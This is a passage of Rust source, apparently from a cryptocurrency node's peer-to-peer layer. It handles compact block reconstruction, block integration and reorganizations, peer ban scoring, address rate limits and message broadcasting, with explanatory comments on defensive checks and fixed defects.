                            .map(|(p, _)| *p)
                            .collect();
                        for peer in others {
                            outgoing.push(Outgoing {
                                peer,
                                message: Message::Inv(vec![InvItem {
                                    kind: InvKind::Tx,
                                    hash: id,
                                }]),
                            });
                        }
                        queue.push(id);
                    }
                    Err(crate::mempool::MempoolError::UnconfirmedDependency(_)) => {
                        g.orphans.add(tx, from, Instant::now());
                    }
                    Err(_) => {}
                }
            }
        }
    }

    /// Submits a block to the chain and prepares its broadcast.
    ///
    /// Returns `false` if the peer deserves to be disconnected.
    /// Mempool transactions **actually useful** to this compact block.
    ///
    /// The previous version cloned the whole mempool for each announcement.
    /// Here we only keep the transactions whose short identifier appears in the
    /// announcement: the memory cost becomes that of a block, not that of the
    /// mempool. The scan remains linear, but a scan does not compare with
    /// sixty-four megabytes of copies.
    fn useful_mempool_txs(
        mempool: &Mempool,
        c: &CompactBlock,
        ids: crate::compact::Ids,
    ) -> HashMap<Hash256, Transaction> {
        let (k0, k1) = crate::compact::short_id_key(&c.header, c.nonce);
        let targeted: HashSet<u64> = c.short_ids.iter().copied().collect();
        let mut m = HashMap::with_capacity(targeted.len());
        for (t, tx) in mempool.by_ids(ids) {
            if targeted.contains(&crate::compact::short_id(k0, k1, &t)) {
                m.insert(t, tx.clone());
            }
        }
        m
    }

    /// What the short identifiers of a compact block to or from peer `id` are
    /// made from: known from the version it announced.
    fn ids_with(g: &Shared, id: u64) -> crate::compact::Ids {
        crate::compact::Ids::with(g.peers.get(&id).map_or(0, |p| p.version))
    }

    /// Checks and reconstructs a compact block whose parent is known.
    ///
    /// Shared by an announcement that arrives in order and by one parked while
    /// its parent was still on its way (see [`Shared::parked`]). Returns false
    /// when the peer must be dropped.
    fn accept_compact(
        g: &mut Shared,
        stats: &Stats,
        c: Box<CompactBlock>,
        id: u64,
        outgoing: &mut Vec<Outgoing>,
    ) -> bool {
        let bid = c.header.block_id();
        let mut drop_peer = false;
        if let Err(e) = g.chain.check_header(&c.header, unix_now()) {
            // --- Defense: the header before the body (BIP 152).
            //
            // The bucket bounds the NUMBER of announcements; it
            // says nothing about their value. An announcement
            // whose header did not carry the work its position
            // requires still made us search the mempool and
            // allocate the reconstruction, under the lock.
            // Now: height, finality, difficulty, timestamp and
            // work are checked on the 160 bytes of the header,
            // and nothing else is touched if one of them fails.
            // These are the same checks that submitting the full
            // block would apply; we only move them earlier.
            //
            // A false header can only come from whoever
            // fabricated it: same penalty as an invalid block,
            // and we request nothing again — its body is worth
            // no more.
            //
            // Exception: what this binary cannot read is not
            // the peer's fault.
            stats
                .compacts_header_rejected
                .fetch_add(1, Ordering::Relaxed);
            match e {
                crate::chain::ChainError::Validation(v)
                    if locally_unverifiable_scheme(&v).is_some() =>
                {
                    report_unverifiable_scheme(locally_unverifiable_scheme(&v).expect("guarded"));
                }
                // Refused for where we stand, not for what it is: no
                // penalty, and the slot of a body we asked for is free. See
                // `refusal_is_contextual`. A header alone is never refused
                // for the depth surcharge or the undo window, which need the
                // block in the index: a kept block is resumed by `integrate`.
                e if refusal_is_contextual(&e)
                    || matches!(e, crate::chain::ChainError::RefusedBefore) =>
                {
                    report_beyond_finality(&e);
                    note_future_block(&e, g.peers.get(&id).and_then(|p| clock_sign_source(p, id)));
                    if let Some(p) = g.peers.get_mut(&id) {
                        p.requested_bodies.remove(&bid);
                    }
                }
                crate::chain::ChainError::Validation(v)
                    if Self::refused_by_age(g, &c.header, None, &v, id) =>
                {
                    stats.invalid_blocks.fetch_add(1, Ordering::Relaxed);
                }
                _ => {
                    stats.invalid_blocks.fetch_add(1, Ordering::Relaxed);
                    if let Some(p) = g.peers.get_mut(&id) {
                        p.ban_score = p.ban_score.saturating_add(MISCONDUCT_BAD_BLOCK);
                        if p.ban_score >= BAN_THRESHOLD {
                            report_banned(stats, p, "invalid block");
                            drop_peer = true;
                        }
                    }
                }
            }
        } else {
            stats.compacts_reconstructed.fetch_add(1, Ordering::Relaxed);
            let available = Self::useful_mempool_txs(&g.mempool, &c, Self::ids_with(g, id));
            match Reconstruction::from_compact(&c, &available) {
                Ok(r) if r.is_complete() => {
                    stats
                        .compacts_without_round_trip
                        .fetch_add(1, Ordering::Relaxed);
                    match r.finish() {
                        Ok(b) => {
                            if let Some(p) = g.peers.get_mut(&id) {
                                p.note_body_delivered(&bid);
                            }
                            drop_peer = !Self::integrate(g, &b, stats, outgoing, id);
                        }
                        Err(_) => {
                            // Plausible but wrong reconstruction:
                            // we request the full block again.
                            outgoing.push(Outgoing {
                                peer: id,
                                message: Message::GetData(vec![InvItem {
                                    kind: InvKind::Block,
                                    hash: bid,
                                }]),
                            });
                        }
                    }
                }
                Ok(r) => {
                    let indices = r.missing().to_vec();
                    if let Some(p) = g.peers.get_mut(&id) {
                        // Beyond the bound, the oldest gives way:
                        // we never keep more than what the peer
                        // can honestly have in flight.
                        if p.pending.len() >= MAX_PENDING_RECONSTRUCTIONS {
                            let oldest = p
                                .pending
                                .iter()
                                .min_by_key(|(_, (cb, _))| cb.header.height)
                                .map(|(k, _)| *k);
                            if let Some(k) = oldest {
                                p.pending.remove(&k);
                            }
                        }
                        p.pending.insert(bid, (*c.clone(), indices.clone()));
                    }
                    outgoing.push(Outgoing {
                        peer: id,
                        message: Message::GetBlockTxn {
                            block: bid,
                            indices,
                        },
                    });
                }
                Err(_) => {
                    // Rejected before even looking for the
                    // transactions: missing coinbase, index
                    // outside the block, absurd count. An
                    // announcement made this way can only come
                    // from the peer that fabricated it — unlike
                    // a wrong Merkle root, which can arise from a
                    // collision of short identifiers. We request
                    // the full block again, and the peer loses
                    // points.
                    if let Some(p) = g.peers.get_mut(&id) {
                        p.ban_score = p.ban_score.saturating_add(MISCONDUCT_CMPCT_REJECTED);
                        if p.ban_score >= BAN_THRESHOLD {
                            report_banned(stats, p, "malformed compact block");
                            drop_peer = true;
                        }
                    }
                    outgoing.push(Outgoing {
                        peer: id,
                        message: Message::GetData(vec![InvItem {
                            kind: InvKind::Block,
                            hash: bid,
                        }]),
                    });
                }
            }
        }
        !drop_peer
    }

    /// A reorganization, for the channel watcher: the abandoned blocks are
    /// handed to it as disconnected, and every block of the winning branch,
    /// from just above the real fork height to the tip, is scanned at its own
    /// height. (Only the last [`crate::chain::RETURNED_BLOCKS`] abandoned
    /// bodies are kept; the fork comes from the reorganization's depth, not
    /// from them.)
    fn queue_reorg_for_channels(g: &mut Shared, fork_height: u64, gone: Vec<Hash256>) {
        // Every transaction of the abandoned branch, not only those of the
        // newest blocks offered back to the mempool.
        g.channel_unscan.extend(gone);
        let tip = g.chain.height();
        for h in fork_height.saturating_add(1)..=tip {
            if let Some(blk) = g.chain.block_at(h) {
                g.channel_scan.push((h, blk.transactions));
            }
        }
    }

    fn integrate(
        g: &mut Shared,
        b: &Block,
        stats: &Stats,
        outgoing: &mut Vec<Outgoing>,
        source: u64,
    ) -> bool {
        let bid = b.header.block_id();
        if g.chain.has_block(&bid) {
            Self::body_arrived(g, source, outgoing);
            return true;
        }
        // Refused already, or built on what was, and asked from this peer
        // before that: its answer is no fault, and its header is all we can
        // use. It is not asked for again; sent all the same, it is one.
        if g.refused.holds(&bid) || g.refused.holds(&b.header.prev_block) {
            let asked = g
                .peers
                .get_mut(&source)
                .is_some_and(|p| p.requested_bodies.remove(&bid).is_some());
            Self::follow_refused(g, &[b.header], source);
            if asked {
                return true;
            }
        }
        let before = g.chain.height();
        // --- While catching up, a deep fork only from a peer we dialed, and
        // within its budget: see `DEEP_FORK_BUDGET`.
        let deep = is_deep_fork(&g.chain, &b.header);
        if deep && deep_fork_refused(g, &b.header, source) {
            stats.deep_forks_ignored.fetch_add(1, Ordering::Relaxed);
            if let Some(p) = g.peers.get_mut(&source) {
                if p.requested_bodies.remove(&bid).is_some() {
                    p.bodies_to_request.clear();
                }
            }
            return true;
        }
        let height_before = g.chain.height();
        let result = g.chain.submit(b, unix_now());
        // Asked from other peers too, it is no longer in flight from them, but
        // they may still be sending it: what they send then is a delivery,
        // not a frame for nothing. Two entry points sending the same blocks
        // over slow links, the one a few seconds behind delivered only bodies
        // the other had brought, was never credited, and was dropped as
        // withholding (lab bench of 0.6.5).
        if g.chain.has_block(&bid) {
            let Shared {
                ref chain,
                ref mut peers,
                ..
            } = *g;
            for (pid, p) in peers.iter_mut() {
                if *pid != source && p.requested_bodies.remove(&bid).is_some() {
                    remember_late(&mut p.late_bodies, bid, chain, Instant::now());
                }
            }
        }
        if deep && matches!(result, Ok(Accept::SideBranch | Accept::Reorganized { .. })) {
            if let Some(p) = g.peers.get_mut(&source) {
                p.deep_forks += 1;
            }
        }
        // A live block: the moment to note whether the tip is now recent.
        // See `chain::FINALITY_HOLD_SECS`.
        g.chain.note_live(unix_now());
        match result {
            Ok(accepted @ (Accept::Extended | Accept::Reorganized { .. })) => {
                stats.blocks_accepted.fetch_add(1, Ordering::Relaxed);
                if let Some(p) = g.peers.get_mut(&source) {
                    p.last_useful = Some(Instant::now());
                    p.last_block = p.last_useful;
                }
                // An accepted block is a stored block. Before, only the blocks
                // this node mined itself reached the disk.
                if let Some(j) = &g.journal {
                    j.record(b);
                    // A reorganization connects the whole winning branch:
                    // every block of it is written, not only this tip. Some
                    // of them, refused for where the node stood when they
                    // came (the depth penalty), were kept in memory only, and
                    // a restart came back on the abandoned branch (red-team
                    // campaign 8). Blocks already written are skipped.
                    if let Accept::Reorganized { depth } = accepted {
                        let fork = height_before.saturating_sub(depth);
                        for h in fork.saturating_add(1)..=g.chain.height() {
                            if let Some(block) = g.chain.block_at(h) {
                                j.record(&block);
                            }
                        }
                    }
                }
                // No longer confirmed, whatever the depth of the block that
                // carried them; before the new tip is noted, which may carry
                // some of them again.
                let gone = g.chain.take_disconnected_txids();
                g.mempool.forget_confirmed(&gone);
                g.mempool.on_block_connected(b);
                // A connected block: hand its transactions to the channel
                // watcher, which scans them for a spend of a funding output
                // after the lock is released.
                let height = g.chain.height();
                let abandoned = g.chain.take_disconnected();
                if g.channels_active {
                    match accepted {
                        Accept::Reorganized { depth } => {
                            Self::queue_reorg_for_channels(g, before.saturating_sub(depth), gone)
                        }
                        _ => g.channel_scan.push((height, b.transactions.clone())),
                    }
                }
                // A reorganization: the transactions of the abandoned blocks
                // go back to the pool, those the winning branch does not
                // already carry. See `Chain::take_disconnected`.
                if !abandoned.is_empty() {
                    let shared = &mut *g;
                    shared.mempool.return_abandoned(
                        &abandoned,
                        &shared.chain.utxo,
                        shared.network,
                        height,
                    );
                }
                // Same rule as when receiving a transaction: the mempool reads
                // the UTXO set in place, it does not copy it.
                g.mempool.revalidate(&g.chain.utxo, g.network, height);
                // Orphans whose parent this block confirms can go in now.
                for tx in &b.transactions {
                    Self::adopt_orphans(g, tx.txid(), stats, outgoing);
                }

                // Broadcast: compact announcement, not the full block.
                //
                // Only to peers whose handshake is complete. Announcing earlier
                // creates a race: the peer requests the block, and its request
                // reaches us before its `verack`.
                let others: Vec<u64> = g
                    .peers
                    .iter()
                    .filter(|(p, e)| **p != source && e.handshaked)
                    .map(|(p, _)| *p)
                    .collect();
                for p in others {
                    outgoing.push(Outgoing {
                        peer: p,
                        message: Message::Inv(vec![InvItem {
                            kind: InvKind::CompactBlock,
                            hash: bid,
                        }]),
                    });
                }
                Self::body_arrived(g, source, outgoing);
                Self::resume_parked(g, stats, bid, source, outgoing)
            }
            Ok(Accept::SideBranch) => {
                // A side branch is valid work: if it wins later, its bodies
                // will be needed. Not writing them made any reorg impossible
                // after a restart.
                //
                // Only a branch close to leading, though: see
                // `SIDE_BRANCH_KEPT_BLOCKS`. Bodies of one further behind
                // stay in memory, bounded; a reorganization writes the whole
                // winning branch anyway.
                if g.chain.side_branch_within(&bid, SIDE_BRANCH_KEPT_BLOCKS)
                    || g.chain.wants_on_disk(&bid)
                {
                    if let Some(j) = &g.journal {
                        j.record(b);
                    }
                }
                Self::body_arrived(g, source, outgoing);
                Self::resume_parked(g, stats, bid, source, outgoing)
            }
            Ok(_) => {
                Self::body_arrived(g, source, outgoing);
                true
            }
            Err(crate::chain::ChainError::UnknownParent(_)) => {
                stats.orphan_blocks.fetch_add(1, Ordering::Relaxed);
                // A block whose parent is unknown should no longer arrive:
                // strict header-based synchronization only requests a body
                // after having checked that it connects. Asking for headers
                // again here would recreate the infinite loop we just fixed. We
                // ignore it, without punishing: it may be a benign race between
                // two announcements.
                true
            }
            Err(crate::chain::ChainError::Validation(v))
                if locally_unverifiable_scheme(&v).is_some() =>
            {
                // The block is not wrong: it is this binary that cannot read
                // it. The peer is not to blame, we do not penalize it; we tell
                // the operator once, and we do not count the block as invalid
                // — it may well not be.
                report_unverifiable_scheme(locally_unverifiable_scheme(&v).expect("guarded"));
                Self::note_refused(g, &b.header, Some(b), &v, source);
                true
            }
            // Refused for where we stand, not for what it is: the peer is not
            // to blame, see `refusal_is_contextual`. If we asked it for that
            // body, its slot is free, and the rest of that batch, which builds
            // on a block we did not take, is not asked for.
            Err(e) if refusal_is_contextual(&e) => {
                // A block that leaves its branch ahead of ours, held back by
                // the depth surcharge or the undo window only, is kept in
                // the index: written to disk like a side block close to
                // leading. Kept in memory only, the large blocks of a deep
                // branch heavier than ours outgrew the side bodies' budget
                // before its surcharge was paid, at every attempt (campaign
                // 10, round 4, `arch`). Heavier than the tip, it is no junk.
                let kept = matches!(
                    e,
                    crate::chain::ChainError::InsufficientWorkForDepth { .. }
                        | crate::chain::ChainError::UndoWindowTooShort { .. }
                ) && g.chain.has_block(&bid);
                if kept
                    && (g.chain.side_branch_within(&bid, SIDE_BRANCH_KEPT_BLOCKS)
                        || g.chain.wants_on_disk(&bid))
                {
                    if let Some(j) = &g.journal {
                        j.record(b);
                    }
                }
                report_beyond_finality(&e);
                note_future_block(
                    &e,
                    g.peers
                        .get(&source)
                        .and_then(|p| clock_sign_source(p, source)),
                );
                // Kept, it is a parent like any other, as a side block is:
                // its slot is freed, the rest of the batch is still asked
                // for, and what waited for it goes through.
                //
                // # The defect this closes (live campaign of 0.6.6, KO-1)
                //
                // The batch was cleared and the compact block parked on it
                // never resumed. After a branch forking twenty blocks deep
                // was released to one node, its neighbors fetched the
                // branch up to the blocks short of the surcharge, then never
                // took the announced block that paid it: they stayed on the
                // old chain for one to two minutes, and dropped the honest
                // relayer as withholding. Nothing is resumed that the chain
                // did not keep: a block refused outright still frees only its
                // slot, and each kept block is resumed once (`has_block`
                // stops a second pass), so no loop and no free work for a
                // peer feeding refused blocks.
                if kept {
                    Self::body_arrived(g, source, outgoing);
                    return Self::resume_parked(g, stats, bid, source, outgoing);
                }
                if let Some(p) = g.peers.get_mut(&source) {
                    if p.requested_bodies.remove(&bid).is_some() {
                        p.bodies_to_request.clear();
                    }
                }
                true
            }
            Err(e) => {
                stats.invalid_blocks.fetch_add(1, Ordering::Relaxed);
                if let crate::chain::ChainError::Validation(v) = &e {
                    if Self::refused_by_age(g, &b.header, Some(b), v, source) {
                        // Its slot is free, and the rest of the batch, built
                        // on it, is not asked for.
                        if let Some(p) = g.peers.get_mut(&source) {
                            if p.requested_bodies.remove(&bid).is_some() {
                                p.bodies_to_request.clear();
                            }
                        }
                        return true;
                    }
                }
                Self::ask_another_for(g, b, source, outgoing);
                if let Some(p) = g.peers.get_mut(&source) {
                    p.ban_score = p.ban_score.saturating_add(MISCONDUCT_BAD_BLOCK);
                    if p.ban_score >= BAN_THRESHOLD {
                        report_banned(stats, p, "invalid block");
                        return false;
                    }
                }
                true
            }
        }
    }

    /// After `b`, an invalid block: its slot is free, and the rest of the batch,
    /// built on it, is not asked for. If its header is good and the body is not
    /// the one it names, the block may be: another peer is asked for it at once.
    ///
    /// One request for each body forged, at [`MISCONDUCT_BAD_BLOCK`] points
    /// each, and only for a body this node had asked the forger for, of a
    /// header whose work is done; none while another peer already has it to
    /// send. So two at most for each connection, and never two copies at once.
    /// Whoever is asked announced nothing: silent, it is not charged, as in
    /// [`Node::maintain_peers`], and the one asked is the one with the fewest
    /// faults, so that a second forger is not asked twice before an honest peer.
    fn ask_another_for(g: &mut Shared, b: &Block, source: u64, outgoing: &mut Vec<Outgoing>) {
        let bid = b.header.block_id();
        let now = Instant::now();
        let mut asked = false;
        if let Some(p) = g.peers.get_mut(&source) {
            if p.requested_bodies.remove(&bid).is_some() {
                p.bodies_to_request.clear();
                asked = true;
            }
            let late = p.late_bodies.len();
            p.late_bodies.retain(|(h, _)| *h != bid);
            asked |= p.late_bodies.len() != late;
        }
        g.asked_again.retain(|(h, id, at)| {
            let this = *h == bid && *id == source;
            asked |= this;
            !this && now.saturating_duration_since(*at) < body_timeout()
        });
        if !asked || b.is_of_its_header() || g.chain.check_header(&b.header, unix_now()).is_err() {
            return;
        }
        let coming = g
            .asked_again
            .iter()
            .any(|(h, id, _)| *h == bid && g.peers.contains_key(id))
            || g.peers
                .values()
                .any(|p| p.requested_bodies.contains_key(&bid));
        if coming {
            return;
        }
        let other = g
            .peers
            .iter()
            .filter(|(id, p)| **id != source && p.handshaked)
            .min_by_key(|(id, p)| (p.ban_score, !p.outbound, **id))
            .map(|(id, _)| *id);
        if let Some(id) = other {
            if g.asked_again.len() >= MAX_ASKED_AGAIN {
                g.asked_again.remove(0);
            }
            g.asked_again.push((bid, id, now));
            outgoing.push(Outgoing {
                peer: id,
                message: Message::GetData(vec![InvItem {
                    kind: InvKind::Block,
                    hash: bid,
                }]),
            });
        }
    }

    /// Remembers that this program refused the block of `header` under a rule,
    /// if that may be one it does not have: see [`crate::refused`]. `body` is
    /// what came with it, if that is what was refused. Returns whether it is
    /// the first time, for a block whose work was done.
    ///
    /// Not a body that is not the one of its header: that header may be the
    /// network's own, and a forged body under it would pass the whole chain
    /// off as refused. Nor a block that spends what this node does not have:
    /// that is its own state or the sender's fault, in any version.
    fn note_refused(
        g: &mut Shared,
        header: &crate::block::BlockHeader,
        body: Option<&Block>,
        why: &crate::validate::ValidationError,
        source: u64,
    ) -> bool {
        use crate::validate::ValidationError as V;
        let parent = g.chain.header_of(&header.prev_block).map(|p| p.height);
        if matches!(why, V::MissingInput(_) | V::DoubleSpend(_))
            || parent.and_then(|h| h.checked_add(1)) != Some(header.height)
            || body.is_some_and(|b| !b.is_of_its_header())
            || !g.chain.proves_work(header)
        {
            return false;
        }
        let Some(before) = g.chain.work_at(&header.prev_block) else {
            return false;
        };
        let reason: String = format!("{why:?}")
            .chars()
            .take(REFUSED_REASON_MAX)
            .collect();
        let tip = g.chain.tip().bits;
        if !g
            .refused
            .note_first(header, before, tip, reason, Instant::now())
        {
            return false;
        }
        Self::follow_refused(g, &[*header], source);
        true
    }

    /// Is a refusal under `why` not to be charged to peer `id`? The work of
    /// that block was done, and the peer speaks a later protocol: a rule this
    /// program does not have, for all it can tell. The first block of a chain
    /// only, and no other is asked for.
    fn refused_by_age(
        g: &mut Shared,
        header: &crate::block::BlockHeader,
        body: Option<&Block>,
        why: &crate::validate::ValidationError,
        id: u64,
    ) -> bool {
        Self::note_refused(g, header, body, why, id)
            && g.peers
                .get(&id)
                .is_some_and(|p| p.version > PROTOCOL_VERSION)
    }

    /// Follows the headers of a refused chain that peer `id` shows.
    fn follow_refused(g: &mut Shared, headers: &[crate::block::BlockHeader], id: u64) {
        let Shared {
            ref chain,
            ref peers,
            ref mut refused,
            ..
        } = *g;
        let source = peers.get(&id).and_then(|p| refused_source(p, id));
        let clock = unix_now().saturating_add(crate::consensus::MAX_FUTURE_TIME);
        refused.follow(headers, chain.tip().bits, source, Instant::now(), |h| {
            h.time <= clock && chain.proves_work(h)
        });
    }

    /// As if `sources` peers had shown a refused chain of `blocks` blocks from
    /// our block at `parent`, each of the work that `bits` says or of that of
    /// our tip, for the tests of what is said of it.
    #[cfg(test)]
    pub(crate) fn show_refused_chain(
        &self,
        parent: u64,
        blocks: u64,
        bits: Option<u32>,
        sources: u64,
    ) {
        let mut g = self.shared.lock().unwrap();
        let (from, tip) = (g.chain.headers()[parent as usize], g.chain.tip());
        let mut v: Vec<crate::block::BlockHeader> = Vec::new();
        for _ in 0..blocks {
            let last = v.last().copied().unwrap_or(from);
            v.push(crate::block::BlockHeader {
                prev_block: last.block_id(),
                height: last.height + 1,
                merkle_root: Hash256([0xfe; 32]),
                bits: bits.unwrap_or(tip.bits),
                ..last
            });
        }
        let before = g.chain.work_at(&from.block_id()).expect("our block");
        let now = Instant::now();
        g.refused
            .note_first(&v[0], before, tip.bits, "a rule".into(), now);
        for s in 1..=sources {
            g.refused.follow(&v, tip.bits, Some(s), now, |_| true);
        }
    }

    /// The chain with more work than ours that this program refuses, if there
    /// is one: see [`crate::refused`].
    pub fn refused_chain(&self) -> Option<crate::refused::RefusedChain> {
        let g = self.shared.lock().unwrap();
        let tip = g.chain.tip();
        g.refused
            .ahead(g.chain.total_work(), tip.bits, Instant::now())
    }

    /// Whether `peer` may still write a new address (or onion name) into a
    /// book: [`ADDR_NEW_PER_INBOUND`] per connection and
    /// [`ADDR_NEW_PER_INBOUND_GROUP_HOUR`] per address group of callers;
    /// [`ADDR_NEW_PER_OUTBOUND`] per connection for a peer we dialed.
    fn may_write_address(
        peer: &Peer,
        per_group: &mut HashMap<(Option<NetGroup>, bool), (Instant, u32)>,
        source: (Option<NetGroup>, bool),
        now: Instant,
    ) -> bool {
        if peer.outbound {
            return peer.addr_added < ADDR_NEW_PER_OUTBOUND;
        }
        if per_group.len() > 4096 {
            per_group
                .retain(|_, (t, _)| now.saturating_duration_since(*t) < Duration::from_secs(3600));
        }
        let hour = per_group.entry(source).or_insert((now, 0));
        if now.saturating_duration_since(hour.0) >= Duration::from_secs(3600) {
            *hour = (now, 0);
        }
        peer.addr_added < ADDR_NEW_PER_INBOUND && hour.1 < ADDR_NEW_PER_INBOUND_GROUP_HOUR
    }

    /// Counts a new address `peer` wrote, see [`Self::may_write_address`].
    fn wrote_address(
        peer: &mut Peer,
        per_group: &mut HashMap<(Option<NetGroup>, bool), (Instant, u32)>,
        source: (Option<NetGroup>, bool),
    ) {
        peer.addr_added = peer.addr_added.saturating_add(1);
        if !peer.outbound {
            if let Some(hour) = per_group.get_mut(&source) {
                hour.1 = hour.1.saturating_add(1);
            }
        }
    }

    /// The compact blocks that were waiting for `parent`, now connected, go
    /// through the normal path. A reconstruction that completes connects its
    /// block and resumes, in turn, the one waiting for it: a whole batch
    /// unrolls without a round trip of its own.
    fn resume_parked(
        g: &mut Shared,
        stats: &Stats,
        parent: Hash256,
        source: u64,
        outgoing: &mut Vec<Outgoing>,
    ) -> bool {
        let (ready, keep): (Vec<_>, Vec<_>) = std::mem::take(&mut g.parked)
            .into_iter()
            .partition(|(_, c)| c.header.prev_block == parent);
        g.parked = keep;
        let mut keep_source = true;
        for (id, c) in ready {
            if g.chain.has_block(&c.header.block_id()) || !g.peers.contains_key(&id) {
                continue;
            }
            stats.compacts_resumed.fetch_add(1, Ordering::Relaxed);
            if !Self::accept_compact(g, stats, c, id, outgoing) {
                if id == source {
                    keep_source = false;
                } else if let Some(p) = g.peers.get_mut(&id) {
                    p.ban_score = p.ban_score.max(BAN_THRESHOLD);
                }
            }
        }
        keep_source
    }

    /// A body has arrived from a peer: its in-flight slot is freed, and the
    /// synchronization with this peer resumes where it was.
    ///
    /// This is the counterpart of the cap on bodies in flight: without this
    /// resumption, a synchronization would stop after the first sixteen bodies.
    fn body_arrived(g: &mut Shared, source: u64, outgoing: &mut Vec<Outgoing>) {
        let Shared {
            ref chain,
            ref mut peers,
            ..
        } = *g;
        if let Some(p) = peers.get_mut(&source) {
            p.continue_sync(source, chain, outgoing, Instant::now(), true);
        }
    }

    /// Announces our own external address to the peers, to get into their
    /// address books and, step by step, into those of the whole network.
    ///
    /// We send a plain `Addr`: a message that even older peers already
    /// understand. No protocol change, hence no break between versions. The
    /// announced address has been verified to be public by the caller; the
    /// peer's address book applies its own routability rules anyway before
    /// keeping it.
    pub fn announce_address(&self, n: crate::wire::NetAddr) {
        let targets: Vec<Arc<Outbox>> = {
            let g = self.shared.lock().unwrap_or_else(|e| e.into_inner());
            g.peers
                .values()
                .filter(|p| p.handshaked)
                .map(|p| p.writer.clone())
                .collect()
        };
        self.broadcast(&targets, &Message::Addr(vec![n]));
    }

    /// Announces a block we have just mined ourselves.
    pub fn announce_block(&self, b: &Block) {
        let bid = b.header.block_id();
        let targets: Vec<Arc<Outbox>> = {
            let g = self.shared.lock().unwrap();
            // Only peers whose handshake is complete: announcing earlier would
            // trigger a request that would reach us before their `verack`, and
            // that we could not serve.
            g.peers
                .values()
                .filter(|p| p.handshaked)
                .map(|p| p.writer.clone())
                .collect()
        };
        let m = Message::Inv(vec![InvItem {
            kind: InvKind::CompactBlock,
            hash: bid,
        }]);
        self.broadcast(&targets, &m);
    }

    /// Broadcasts a local transaction.
    /// Sends a message to a peer, outside the lock, noting the requested
    /// bodies as `handle` does.
    fn send_to(&self, id: u64, m: &Message) {
        let mut part = None;
        let writer = {
            let mut g = self.shared.lock().unwrap();
            match for_peer(&g, id, m) {
                ForPeer::Unchanged => {}
                ForPeer::Part(p) => part = Some(p),
                ForPeer::Withheld => return,
            }
            let m = part.as_ref().unwrap_or(m);
            g.peers.get_mut(&id).map(|p| {
                p.note_sent(m, Instant::now());
                p.writer.clone()
            })
        };
        if let Some(s) = writer {
            let m = part.as_ref().unwrap_or(m);
            let frame = frame_of(m, self.magic);
            if must_deliver(m) {
                let _ = s.push_force(frame);
            } else {
                self.queue(&s, frame);
            }
        }
    }

    /// Offers the pending transactions again to every established peer.
    /// Called every [`MEMPOOL_REBROADCAST`] by the node's loop: a peer that
    /// missed one (refused child, connection cut, restart) gets it back.
    /// Returns the number of transactions announced.
    /// Asks the outbound peers for their addresses again. The address books
    /// were filled only at the handshake: an onion service that appeared
    /// afterwards — a Raspberry Pi turned into a hidden node — stayed unknown
    /// to every node already connected, until its next restart. Called every
    /// ten minutes; the reply is bounded by each peer's bucket.
    pub fn ask_addresses(&self) -> usize {
        let targets: Vec<Arc<Outbox>> = {
            let mut g = self.shared.lock().unwrap();
            g.peers
                .values_mut()
                .filter(|p| p.handshaked && p.outbound)
                .map(|p| {
                    // Each reply may bring the onion names that appeared
                    // since: a long-lived link keeps teaching them.
                    p.onion_added = 0;
                    p.writer.clone()
                })
                .collect()
        };
        self.broadcast(&targets, &Message::GetAddr);
        targets.len()
    }

    pub fn announce_mempool(&self) -> usize {
        // Peers grouped by what they can read. Each group gets the pool
        // without what it cannot read (see `for_peer`).
        let (groups, pending) = {
            let g = self.shared.lock().unwrap();
            // The whole pool, not just its top: a peer behind by thousands
            // reconciles the rest here, bounding its own intake. See
            // `Mempool::announcement_window`.
            let pending = g.mempool.announcement_window(MEMPOOL_REOFFER_MAX_TXS);
            let mut by_reads: Vec<(Reads, Vec<Arc<Outbox>>)> = Vec::new();
            for p in g.peers.values().filter(|p| p.handshaked) {
                let reads = Reads::of(g.network, p.version);
                match by_reads.iter_mut().find(|(r, _)| *r == reads) {
                    Some((_, writers)) => writers.push(p.writer.clone()),
                    None => by_reads.push((reads, vec![p.writer.clone()])),
                }
            }
            let groups: Vec<(Vec<Arc<Outbox>>, Vec<Hash256>)> = by_reads
                .into_iter()
                .map(|(reads, writers)| {
                    let readable = pending
                        .iter()
                        .filter(|h| reads.pending(&g.mempool, h))
                        .copied()
                        .collect();
                    (writers, readable)
                })
                .collect();
            (groups, pending)
        };
        if pending.is_empty() {
            return 0;
        }
        let inv = |hashes: &[Hash256]| {
            Message::Inv(
                hashes
                    .iter()
                    .map(|hash| InvItem {
                        kind: InvKind::Tx,
                        hash: *hash,
                    })
                    .collect(),
            )
        };
        for (writers, readable) in groups {
            if !readable.is_empty() {
                self.broadcast(&writers, &inv(&readable));
            }
        }
        pending.len()
    }

    pub fn announce_tx(&self, txid: Hash256) {
        let targets: Vec<Arc<Outbox>> = {
            let g = self.shared.lock().unwrap();
            g.peers
                .values()
                .filter(|p| {
                    p.handshaked && Reads::of(g.network, p.version).pending(&g.mempool, &txid)
                })
                .map(|p| p.writer.clone())
                .collect()
        };
        let m = Message::Inv(vec![InvItem {
            kind: InvKind::Tx,
            hash: txid,
        }]);
        self.broadcast(&targets, &m);
    }

    /// Queues a frame for a peer without ever waiting. A full queue drops the
    /// frame for that peer only, and is counted.
    fn queue(&self, writer: &Outbox, frame: Arc<[u8]>) {
        if writer.push(frame) == Push::Full {
            self.stats.outbox_dropped.fetch_add(1, Ordering::Relaxed);
        }
    }

    /// Queues one message for several peers: serialized once, shared by all,
    /// and never waited for — the defect of v0.4.8 was exactly this loop
    /// writing to each peer in turn, and stopping at the first that did not
    /// read.
    fn broadcast(&self, targets: &[Arc<Outbox>], m: &Message) {
        if targets.is_empty() {
            return;
        }
        let frame = frame_of(m, self.magic);
        for s in targets {
            self.queue(s, frame.clone());
        }
    }
}

/// A message framed for the wire, ready to be shared between queues.
fn frame_of(m: &Message, magic: [u8; 4]) -> Arc<[u8]> {
    m.frame(magic).into()
}

/// The small frames that are never dropped from a full queue: their sending
/// is recorded (`note_sent`, `pending_ping`, a reconstruction in `pending`)
/// or the handshake depends on them. Dropping a request while noting it as
/// sent would later blame an honest peer for not answering a question it
/// never received. They go to the outbox's control lane, ahead of bulk data.
fn must_deliver(m: &Message) -> bool {
    matches!(
        m,
        Message::GetData(_)
            | Message::GetBlockTxn { .. }
            | Message::GetHeaders { .. }
            | Message::Ping(_)
            | Message::Version { .. }
            | Message::VerAck
    )
}

mod own;
mod seals;
mod tower;
pub use seals::{SealInfo, MISCONDUCT_FALSE_SEAL, MISCONDUCT_UNASKED_SEALS};

#[cfg(test)]
mod tests {
    /// "I cannot verify" is not the peer's fault.
    ///
    /// A block or a transaction whose signature belongs to a known scheme that
    /// is absent from this build costs the peer no points. A bad signature, on
    /// the other hand, always costs points: the distinction cannot be used to
    /// flood for free.
    #[test]
